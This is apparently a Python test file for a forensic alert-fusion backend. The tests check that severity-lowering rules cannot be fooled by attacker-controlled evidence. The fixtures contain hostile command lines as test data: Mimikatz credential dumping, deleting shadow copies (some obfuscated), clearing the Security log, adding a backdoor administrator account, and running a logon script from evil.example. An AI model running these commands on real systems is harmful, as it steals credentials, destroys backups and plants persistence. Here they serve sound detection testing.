"""Night review Y (2026-12-15, the two independent reviews of the night fixes). One rule
runs through every item: a LOWERING rule never trusts a fact the attacker controls.
Each class holds the attack shape that got lowered (it must now keep its rating) and
the benign shape the rule was written for (it must still be lowered).
Synthetic hosts, users and addresses only (TEST-NET, example names).

  1  an old id now owned by a different object           (correlate._legacy_aliases)
  4  our own collection, proven by structured fields      (catalogue own-collection*)
  5  a cut command proves no absence                      (mapper truncation, claim rules)
  6  the domain's logon script, from this case's DCs      (pattern logon_script)
  7  obfuscation beats a "lacks" test                     (weighting.own_text)
  8  client-supplied workstation names are not egress     (rules_identity._public_remote)
 10  presence, installation and execution are different   (pattern remote_access_tools)
 11  a control flag is a whole argument token             (correlate._rat_groups)
 12  task and service logons from local jobs are one class (correlate._fast_spread)
"""
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate, render, schema, store, weighting  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402

from test_fusion_rules_identity import WIN, win, graph  # noqa: E402
from test_fusion_night_fix_b import HAY, assert_lowered_row, at, event, fuse, hay, hosts, row, titled  # noqa: E402

EVTX = "DetectRaptor.Windows.Detection.Evtx"
A1 = "asset:endpoint:C.1"


def _benign(target):
    return {"target": target, "verdict": "benign", "attribution": "it_admin", "reason": "expected"}


# ---------------------------------------------------------------------------- 1
class AnOldIdOwnedByAnotherObject(unittest.TestCase):
    """Process A (offset time, old id ...10:00:00) and process B, the same PID reused at
    10:00Z, whose CURRENT id is A's old one. A verdict saved on the old id must land on
    neither: the analyst may have judged A."""

    def _g(self):
        g = correlate.FusionGraph(case_id="c")
        memo = {}
        tok = correlate._FID_PARTS.set(memo)
        try:
            a_new, x = f"process:{A1}:4400:2026-05-01T05:00:00", f"process:{A1}:4400:2026-05-01T10:00:00"
            g.upsert(schema.Entity(id=a_new, type="process", label="a", attrs={"legacy_ids": [x]}))
            g.upsert(schema.Entity(id=x, type="process", label="b", attrs={}))
            fa = correlate.Finding(id=correlate._fid("osname", a_new), title="A", severity="high",
                                   confidence="high", summary="s", entity_ids=[a_new])
            fb = correlate.Finding(id=correlate._fid("osname", x), title="B", severity="high",
                                   confidence="high", summary="s", entity_ids=[x])
            g.add_finding(fa)
            g.add_finding(fb)
            correlate._legacy_aliases(g, memo)
        finally:
            correlate._FID_PARTS.reset(tok)
        return g, fa, fb, a_new, x

    def test_a_finding_verdict_on_the_colliding_id_applies_to_neither(self):
        g, fa, fb, _, _ = self._g()
        self.assertEqual(sorted([fa.id, fb.id]), g.alias_conflicts[fb.id])
        correlate._apply_dispositions(g, [_benign(fb.id)])
        self.assertEqual(("high", "high"), (fa.severity, fb.severity))
        self.assertNotIn(fb.id, fa.aliases)

    def test_an_entity_verdict_on_the_colliding_id_applies_to_neither(self):
        g, fa, fb, a_new, x = self._g()
        self.assertEqual(sorted([a_new, x]), g.alias_conflicts[x])
        self.assertNotIn(x, g.entity_aliases)
        correlate._apply_dispositions(g, [_benign(x)])
        self.assertEqual(("high", "high"), (fa.severity, fb.severity))

    def test_the_stored_decision_needs_review_and_no_reader_applies_it(self):
        g, fa, fb, _, x = self._g()
        d = store._carry_decisions(g, {"dispositions": [_benign(fb.id)],
                                       "timeline_validations": [{"finding_id": fb.id, "status": "false_positive"}],
                                       "identity_links": [{"id": "l1", "a_id": x, "b_id": "account:aws:y",
                                                           "decision": "confirmed"}],
                                       "identity_verdicts": [{"accounts": [x], "verdict": "compromised"}]})
        for f in ("dispositions", "timeline_validations", "identity_links", "identity_verdicts"):
            self.assertTrue(d[f][0].get("needs_review"), f)
        self.assertEqual({}, render.analyst_verdicts(d["dispositions"], d["timeline_validations"], g))
        self.assertEqual({}, store._identity_decisions(d))
        self.assertIsNone(store._identity_verdict_for(d["identity_verdicts"], [x]))


# ---------------------------------------------------------------------------- 4
AGENT = "C:\\Program Files\\Velociraptor\\Velociraptor.exe"
OBF = "Potential PowerShell Command Line Obfuscation"


def _hay_raw(title, details, *, host="WS01", user="LAB\\alice", level="high"):
    return {"Title": title, "Level": level, "Channel": "Sec", "EID": 4688, "Computer": host,
            "Timestamp": "2026-03-02T10:00:00Z", "Details": details + f" ¦ User: {user}",
            "_hostname": host, "_client_id": f"C.{host}"}


class OwnCollectionNeedsProvenance(unittest.TestCase):
    def _sev(self, details, user="LAB\\alice", title=OBF, parent=None, errors=None):
        r = _hay_raw(title, details, user=user)
        if parent:                     # the parent the source logged in its own column
            r["_Event"] = {"EventData": {"ParentImage": parent}}
        g = fuse({HAY: [r]}, errors=errors)
        return [f.severity for f in titled(g, title) if not f.title.startswith("Lowered")], g

    def test_started_by_the_installed_agent_is_lowered(self):
        errors = []
        sevs, g = self._sev("Cmdline: powershell.exe -NoProfile -Command x ¦ Proc: C:\\Windows\\System32\\"
                            "WindowsPowerShell\\v1.0\\powershell.exe", parent=AGENT, errors=errors)
        self.assertEqual([], [s for s in sevs if s == "high"])
        self.assertTrue(titled(g, "Lowered by rule own-collection"))
        assert_lowered_row(self, g, OBF, "own-collection", errors)

    def test_a_tool_path_in_the_arguments_proves_nothing(self):
        sevs, _ = self._sev("Cmdline: C:\\Users\\Public\\m.exe privilege::debug sekurlsa::logonpasswords "
                            "C:\\Program Files\\Velociraptor\\Tools\\unused ¦ Proc: C:\\Users\\Public\\m.exe",
                            title="HackTool - Mimikatz Execution", parent="C:\\Windows\\System32\\cmd.exe")
        self.assertEqual(["high"], sevs)

    def test_a_parent_named_like_the_agent_in_a_user_folder_proves_nothing(self):
        sevs, _ = self._sev("Cmdline: powershell.exe -NoProfile -Command x ¦ Proc: C:\\Windows\\System32\\"
                            "WindowsPowerShell\\v1.0\\powershell.exe", parent="C:\\Users\\Public\\velociraptor.exe")
        self.assertEqual(["high"], sevs)

    def test_the_whole_known_script_as_the_machine_account_is_lowered(self):
        errors = []
        g = fuse({HAY: [hay(OBF, TRIAGE_FULL, user="WS01$")]}, errors=errors)
        self.assertEqual([], [f for f in g.findings if f.severity == "high"])
        self.assertTrue(titled(g, "Lowered by rule own-collection-script"))
        assert_lowered_row(self, g, OBF, "own-collection-script", errors)

    def test_the_known_script_with_anything_appended_keeps_its_rating(self):
        tampered = TRIAGE_FULL[:-1] + ';net user backdoor P4ss! /add;net localgroup administrators backdoor /add"'
        g = fuse({HAY: [hay(OBF, tampered, user="WS01$")]})
        self.assertEqual(["high"], [f.severity for f in titled(g, OBF)])


# ---------------------------------------------------------------------------- 5
def _evtx(rule, cmd, h="WS40", **data):
    return {"EventTime": "2026-03-01T10:00:00Z", "Computer": h, "Channel": "Security",
            "EventID": 4688, "Detection": {"Name": rule},
            "EventData": dict({"NewProcessName": "C:\\Windows\\System32\\cmd.exe", "CommandLine": cmd}, **data),
            "Message": "A new process has been created.", "_hostname": h, "_client_id": f"C.{h}"}


SHADOW = "T1490-Delete Volume Shadow Copies"


class ACutCommandProvesNoAbsence(unittest.TestCase):
    def test_a_deletion_past_the_display_cut_keeps_its_title(self):
        cmd = "powershell.exe -c \"$a='" + "x" * 2100 + "'; vssadmin.exe delete shadows /all /quiet\""
        ents, _ = map_agentic({EVTX: [_evtx(SHADOW, cmd)]}, run_id="r1")
        (e,) = [e for e in ents if (e.attrs or {}).get("detection") == SHADOW]
        self.assertIn("delete shadows", e.attrs["ev_cmdline"])          # the full command, kept apart
        self.assertTrue(e.attrs.get("truncated"))                        # the display Details was cut
        self.assertLessEqual(len(e.attrs["details"]), 2000)
        g = fuse({EVTX: [_evtx(SHADOW, cmd)]})
        self.assertEqual([], titled(g, "(no deletion") + titled(g, "Lowered by rule claim-shadow"))
        self.assertTrue(titled(g, "shadow copies deleted"))          # the content rule reads the tail too

    def test_a_backup_creating_a_copy_is_still_named_for_what_it_does(self):
        g = fuse({EVTX: [_evtx(SHADOW, '"C:\\Windows\\system32\\vssadmin.exe" Create Shadow /AutoRetry=15 '
                                       '/For=\\\\?\\Volume{0e0e0e0e-1111-2222-3333-444455556666}\\',
                               NewProcessName="C:\\Windows\\System32\\vssadmin.exe")]})
        self.assertTrue(titled(g, "Lowered by rule claim-shadow-deletion-not-in-command"))

    def test_a_create_followed_by_anything_else_is_not_the_harmless_shape(self):
        g = fuse({HAY: [hay("Shadow Copies Deletion Using Operating Systems Utilities",
                            "vssadmin.exe create shadow /for=C: & wmic shadowcopy where 1=1 call terminate")]})
        self.assertEqual([], titled(g, "(no deletion"))

    def test_a_script_cut_by_the_display_cap_is_unknown(self):
        body = "public struct TOKEN_PRIVILEGES { public int PrivilegeCount; } " + "// pad " * 400 \
            + "Invoke-Mimikatz -Command sekurlsa::logonpasswords"
        g = fuse({HAY: [{"Title": "T1059.001-Mimikatz Execution via PowerShell", "Level": "medium",
                         "Channel": "Microsoft-Windows-PowerShell/Operational", "EID": 4104, "Computer": "WS01",
                         "Timestamp": "2026-03-02T10:00:00Z", "Details": "ScriptBlock: " + body,
                         "_hostname": "WS01", "_client_id": "C.WS01"}]})
        self.assertEqual([], titled(g, "(no Mimikatz command") + titled(g, "Lowered by rule claim-mimikatz"))
        self.assertTrue(titled(g, "Mimikatz Execution via PowerShell"))

    def test_a_history_line_cut_at_400_characters_is_unknown(self):
        line = "Get-Item x -encoding UTF8 " + "a" * 400 + " ; powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"
        row = {"Line": line, "RuleName": "T1059.001-Use of Base64 Commands", "_hostname": "WS01", "_client_id": "C.WS01"}
        ents, _ = map_agentic({"DetectRaptor.Windows.Detection.Powershell.PSReadline": [row]}, run_id="r1")
        (e,) = [e for e in ents if (e.attrs or {}).get("command")]
        self.assertTrue(e.attrs.get("truncated"))
        weighting.apply_entity(e, weighting.load())
        self.assertNotIn("weighting", e.attrs)                       # not "(no base64 in the command)"
        e.attrs.pop("truncated")
        weighting.apply_entity(e, weighting.load())                  # the same cut line, taken as whole,
        self.assertEqual("claim-base64-not-in-command", e.attrs["weighting"]["rule"])   # is what fired

    def test_one_part_of_a_split_script_block_is_partial(self):
        ents, _ = map_agentic({EVTX: [dict(_evtx("T1059.001-Mimikatz Execution via PowerShell", ""),
                                           EventID=4104, EventData={"ScriptBlockText": "TOKEN_PRIVILEGES x",
                                                                    "MessageNumber": 1, "MessageTotal": 3})]},
                              run_id="r1")
        (e,) = [e for e in ents if "Mimikatz" in str((e.attrs or {}).get("detection"))]
        self.assertTrue(e.attrs.get("truncated"))


# ---------------------------------------------------------------------------- 7
class ObfuscationBeatsALacksTest(unittest.TestCase):
    def test_caret_and_quote_split_verbs_are_still_seen(self):
        for cmd in ('vssadmin.exe del^ete shadows /all /quiet', 'vssadmin.exe "dele"te shadows /all /quiet'):
            g = fuse({HAY: [hay("Shadow Copies Deletion Using Operating Systems Utilities", cmd)]})
            self.assertEqual([], titled(g, "(no deletion"), cmd)
        g = fuse({HAY: [hay("Suspicious Eventlog Clearing or Configuration Change Activity",
                            "wevtutil.exe sl Microsoft-Windows-PrintService/Operational /e:true & wevtutil c^l Security")]})
        self.assertEqual([], titled(g, "clears nothing"))

    def test_text_that_cannot_be_read_back_never_lowers(self):
        g = fuse({HAY: [hay("Suspicious Eventlog Clearing or Configuration Change Activity",
                            'wevtutil.exe sl Foo /e:true & set x=clx& wevtutil %x:~0,2% Security')]})
        self.assertEqual([], titled(g, "clears nothing"))

    def test_the_plain_benign_shapes_are_still_lowered(self):
        g = fuse({HAY: [hay("Suspicious Eventlog Clearing or Configuration Change Activity",
                            "wevtutil.exe sl Microsoft-Windows-PrintService/Operational /e:true",
                            proc="C:\\Windows\\System32\\wevtutil.exe")]})
        self.assertTrue(titled(g, "clears nothing"))


# ---------------------------------------------------------------------------- 6
class LogonScriptsFromThisCasesDomain(unittest.TestCase):
    def _g(self, victim_cmd=None, server="dc01"):
        g = schema.FusionGraph(case_id="c")
        hs = hosts(g, 7)
        dc = "asset:endpoint:dc01"
        g.upsert(schema.Entity(id=dc, type="asset", label="DC01", attrs={"_assets": [dc], "role": "domain controller"}))
        g.upsert(schema.Entity(id="account:domain:lab\\carol", type="account", label="lab\\carol",
                               attrs={"_assets": hs, "user": "carol"}))
        for h in hs:                   # each host's log starts at T0: the script runs from the start
            g.relate(schema.Relationship("account:domain:lab\\carol", h, "authenticated", ts=at(),
                                         attrs={"logon_type": "2", "event_id": 4624}))
        rows = [row(g, event(g, f"ev{i}-{d}", h, at(days=d, hours=1 + i), title="Uncommon Userinit Child Process",
                             channel="Security",
                             ev_cmdline=f'C:\\Windows\\system32\\cmd.exe /c \\\\{server}\\NETLOGON\\map.bat'))
                for i, h in enumerate(hs[:6]) for d in range(3)]
        victim = row(g, event(g, "victim", hs[6], at(days=4), title="Uncommon Userinit Child Process",
                              ev_cmdline=victim_cmd)) if victim_cmd else None
        correlate._logon_script(g, {})
        return rows, victim

    def test_the_domains_own_script_from_its_dc_is_lowered(self):
        rows, _ = self._g()
        self.assertEqual({("medium", "logon-script")}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in rows})

    def test_the_same_name_on_another_server_keeps_its_rating(self):
        _, v = self._g('C:\\Windows\\system32\\cmd.exe /c \\\\evil.example\\NETLOGON\\map.bat & net user bd P4ss! /add')
        self.assertEqual(("high", None), (v.severity, v.lowered_by))
        _, v = self._g('C:\\Windows\\system32\\cmd.exe /c \\\\198.51.100.9\\netlogon\\map.bat & powershell -enc SQBFAFgA')
        self.assertEqual(("high", None), (v.severity, v.lowered_by))

    def test_the_right_script_with_extra_operations_keeps_its_rating(self):
        _, v = self._g('C:\\Windows\\system32\\cmd.exe /c \\\\dc01\\NETLOGON\\map.bat & net user bd P4ss! /add')
        self.assertEqual(("high", None), (v.severity, v.lowered_by))

    def test_a_server_not_in_this_case_is_never_the_domains_share(self):
        rows, _ = self._g(server="fs99")
        self.assertEqual({"high"}, {f.severity for f in rows})


# ---------------------------------------------------------------------------- 8
class WorkstationNamesAreNotEgress(unittest.TestCase):
    def test_three_names_one_account_minutes_apart_is_not_the_organisations_egress(self):
        rows = [win("eve", "SRV1", 4624, 10, ip="203.0.113.60", ws=f"LAPTOP-{i}", pkg="Negotiate", at=i * 3)
                for i in range(3)]
        g = graph({WIN: rows})
        self.assertNotIn("203.0.113.60", g.__dict__.get("egress_addresses") or set())
        (f,) = [f for f in g.findings if "public address 203.0.113.60" in f.title]
        self.assertEqual(("high", None), (f.severity, f.lowered_by))
        h = [e.id for e in g.by_type("asset")][0]
        s = row(g, event(g, "rdp1", h, at(), title="External Remote RDP Logon from Public IP", eid_num=4624,
                         details="Type: 10 ¦ TgtUser: eve ¦ SrcIP: 203.0.113.60"))
        correlate._egress_logons(g, {})
        self.assertEqual(("high", None), (s.severity, s.lowered_by))

    def test_failed_logons_do_not_make_an_address_the_egress(self):
        rows = [win(f"u{i}", "SRV1", 4625, 3, ip="203.0.113.61", at=i * 24 * 60) for i in range(2)]
        rows.append(win("eve", "SRV1", 4624, 3, ip="203.0.113.61", at=3 * 24 * 60))
        g = graph({WIN: rows})
        self.assertNotIn("203.0.113.61", g.__dict__.get("egress_addresses") or set())

    def test_guessing_that_worked_through_several_names_stays_high(self):
        rows = [win("bob", "SRV1", 4625, 3, ip="10.1.1.70", ws=f"PC{i}", at=i) for i in range(6)]
        rows.append(win("bob", "SRV1", 4624, 3, ip="10.1.1.70", ws="PC9", at=8))
        (f,) = [f for f in graph({WIN: rows}).findings if f.title.startswith("Successful logon as")]
        self.assertEqual(("high", None), (f.severity, f.lowered_by))

    def test_many_accounts_getting_in_on_many_days_is_still_the_egress(self):
        rows = [win(f"u{i}", "SRV1", 4624, 3, ip="203.0.113.62", ws="GW", at=i * 3 * 24 * 60) for i in range(4)]
        g = graph({WIN: rows})
        self.assertIn("203.0.113.62", g.__dict__.get("egress_addresses") or set())


# ---------------------------------------------------------------------------- 10, 11
class RemoteToolEvidence(unittest.TestCase):
    P = {"control_flags": ["--control"], "recent_days": 30, "fleet_hosts": 3}

    def _rat(self, g):
        correlate._remote_access_tools(g, dict(self.P))
        return {f.title: f for f in g.findings if "T1219" in f.mitre}

    def test_amcache_alone_says_recorded_not_ran(self):
        g = schema.FusionGraph(case_id="c")
        (h,) = hosts(g, 1)
        event(g, "amc", h, at(days=2), flags=(), artifact="DetectRaptor.Windows.Detection.Amcache",
              detection="RMM - ToolY", path="c:\\users\\bob\\downloads\\toolyqs.exe")
        (f,) = self._rat(g).values()
        self.assertEqual("medium", f.severity)
        self.assertIn("recorded in Amcache", f.title)
        self.assertNotIn(" ran ", f.title + " ")

    def test_a_program_files_path_in_amcache_is_not_an_installation(self):
        g = schema.FusionGraph(case_id="c")
        (h,) = hosts(g, 1)
        event(g, "amc", h, at(days=2), flags=(), artifact="DetectRaptor.Windows.Detection.Amcache",
              detection="RMM - ToolY", path="c:\\program files\\tooly\\tooly.exe")
        (f,) = self._rat(g).values()
        self.assertNotIn("installed", f.title)

    def test_recorded_only_on_several_hosts_is_one_row(self):
        g = schema.FusionGraph(case_id="c")
        for i, h in enumerate(hosts(g, 4)):
            event(g, f"amc{i}", h, at(days=2), flags=(), artifact="DetectRaptor.Windows.Detection.Amcache",
                  detection="RMM - ToolY", path="c:\\program files\\tooly\\tooly.exe")
        (f,) = self._rat(g).values()
        self.assertEqual(("medium", "Remote-access tool ToolY recorded in Amcache on 4 hosts"), (f.severity, f.title))

    def test_a_prefetch_run_from_downloads_is_high(self):
        g = schema.FusionGraph(case_id="c")
        (h,) = hosts(g, 1)
        event(g, "pf", h, at(days=2), flags=(), artifact="DetectRaptor.Windows.Detection.Prefetch",
              detection="RMM - ToolY", path="c:\\users\\bob\\downloads\\toolyqs.exe")
        (f,) = self._rat(g).values()
        self.assertEqual("high", f.severity)
        self.assertIn("ran from a user-writable folder", f.title)

    def test_a_folder_named_like_a_flag_is_not_a_flag(self):
        g = schema.FusionGraph(case_id="c")
        (h,) = hosts(g, 1)
        event(g, "z1", h, at(days=40), title="Remote Access Tool - ToolY Execution", eid_num=4688,
              ev_proc="C:\\Program Files\\--control\\ToolY.exe", ev_cmdline='"C:\\Program Files\\--control\\ToolY.exe"')
        self.assertEqual([], [t for t in self._rat(g) if "remote-control flag" in t])

    def test_a_real_flag_argument_still_counts(self):
        g = schema.FusionGraph(case_id="c")
        (h,) = hosts(g, 1)
        event(g, "z1", h, at(days=40), title="Remote Access Tool - ToolY Execution", eid_num=4688,
              ev_proc="C:\\Program Files\\ToolY\\ToolY.exe", ev_cmdline='"C:\\Program Files\\ToolY\\ToolY.exe" --control 123')
        self.assertTrue([t for t in self._rat(g) if "remote-control flag" in t])


# ---------------------------------------------------------------------------- 12
class JobLogonsAreOneClass(unittest.TestCase):
    def _f(self, types, src="-"):
        g = schema.FusionGraph(case_id="c")
        hs = hosts(g, len(types) + 2)
        g.upsert(schema.Entity(id="account:domain:corp\\svcjob", type="account", label="corp\\svcjob",
                               attrs={"_assets": hs[:len(types)], "user": "svcjob"}))
        g.upsert(schema.Entity(id="account:domain:corp\\carol", type="account", label="corp\\carol",
                               attrs={"_assets": hs, "user": "carol"}))
        for i, h in enumerate(hs):
            g.relate(schema.Relationship("account:domain:corp\\carol", h, "authenticated", ts=at(),
                                         attrs={"logon_type": "2", "event_id": 4624}))
            if i < len(types):
                g.relate(schema.Relationship("account:domain:corp\\svcjob", h, "authenticated",
                                             ts=at(days=5, hours=i * 2),
                                             attrs={"logon_type": types[i], "event_id": 4624, "src_ip": src}))
                p = f"process:{h}:1"
                g.upsert(schema.Entity(id=p, type="process", label="job.exe (1)", attrs={"_assets": [h]}))
                g.relate(schema.Relationship("account:domain:corp\\svcjob", p, "executed"))
        correlate._account_spread_findings(g)
        (f,) = [f for f in g.findings if f.kind == "cross_host" and "svcjob" in f.title]
        return f

    def test_task_and_service_logons_from_local_jobs_keep_the_counterweight(self):
        self.assertEqual("medium", self._f(["4", "5"] * 6).severity)

    def test_a_network_logon_among_them_is_no_job(self):
        self.assertEqual("high", self._f(["4", "5"] * 5 + ["3", "3"]).severity)


# The bundled ticket-triage artifact's whole inline command (CacheTickets), as a 4688 row records it.
TRIAGE_FULL = (
    'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$ErrorActionPreference=\\"SilentlyContinue\\";function gf($b,$pat){$m=[regex]::Match($b,$pat);if($m.Success){$m.Groups[1].Value.Trim()}else{$null}};$txt=(& klist 2>&1 | Out-String);$logon=\\"0x0\\"; if($txt -match \\"Current LogonId is 0:0x([0-9a-fA-F]+)\\"){ $logon=(\\"0x\\"+$Matches[1]) };$out=@();$ms=[regex]::Matches($txt,\\"(?ms)^#(?<Idx>d+)>\\s*(?<Block>.*?)(?=^#\\d+>|\\z)\\");foreach($m in $ms){$idx=[int]$m.Groups[\\"Idx\\"].Value;$b=$m.Groups[\\"Block\\"].Value;$client=gf $b \\"(?m)^\\s*Client:\\s*(.+?)\\s*$\\";$server=gf $b \\"(?m)^\\s*Server:\\s*(.+?)\\s*$\\";$enctype=gf $b \\"(?m)^\\s*KerbTicket Encryption Type:\\s*(.+?)\\s*$\\";$flags=gf $b \\"(?m)^\\s*Ticket Flags\\s*(.+?)\\s*$\\";$st=gf $b \\"(?m)^\\s*Start Time:\\s*(.+?)\\s*$\\";$et=gf $b \\"(?m)^\\s*End Time:\\s*(.+?)\\s*$\\";$rt=gf $b \\"(?m)^\\s*Renew Time:\\s*(.+?)\\s*$\\";$kdc=gf $b \\"(?m)^\\s*Kdc Called:\\s*(.*?)\\s*$\\";$days=$null; $hours=$null; $life=$null; $sy=$null; $ey=$null;try{$stc=($st -replace \\"\\s*\\(local\\)\\s*\\",\\"\\").Trim();$etc=($et -replace \\"\\s*\\(local\\)\\s*\\",\\"\\").Trim();$sd=[datetime]::Parse($stc);$ed=[datetime]::Parse($etc);$ts=($ed-$sd);$days=[int]([math]::Floor($ts.TotalDays));$hours=[int]([math]::Floor($ts.TotalHours));$life = if($ts.TotalDays -ge 1){ \\"{0}d {1}h\\" -f $days, $ts.Hours } else { \\"{0}h {1}m\\" -f $ts.Hours, $ts.Minutes };}catch{}try{$sy=[int]([regex]::Match($st,\\"(\\d{4})\\").Groups[1].Value);$ey=[int]([regex]::Match($et,\\"(\\d{4})\\").Groups[1].Value);}catch{}$tt= if($server -match \\"^(?i)krbtgt/\\"){ \\"TGT\\" } else { \\"TGS\\" };$out += [pscustomobject]@{Source=\\"CACHE\\";LogonIdHex=$logon;TicketType=$tt;TicketIndex=$idx;Client=$client;Server=$server;EncType=$enctype;TicketFlags=$flags;StartTime=$st;EndTime=$et;RenewTime=$rt;KdcCalled=$kdc;LifetimeDays=$days;LifetimeHours=$hours;Lifetime=$life;LifetimeYears=if($sy -ne $null -and $ey -ne $null){ ($ey-$sy) } else { $null }};};$out | ConvertTo-Json -Compress"')


if __name__ == "__main__":
    unittest.main()
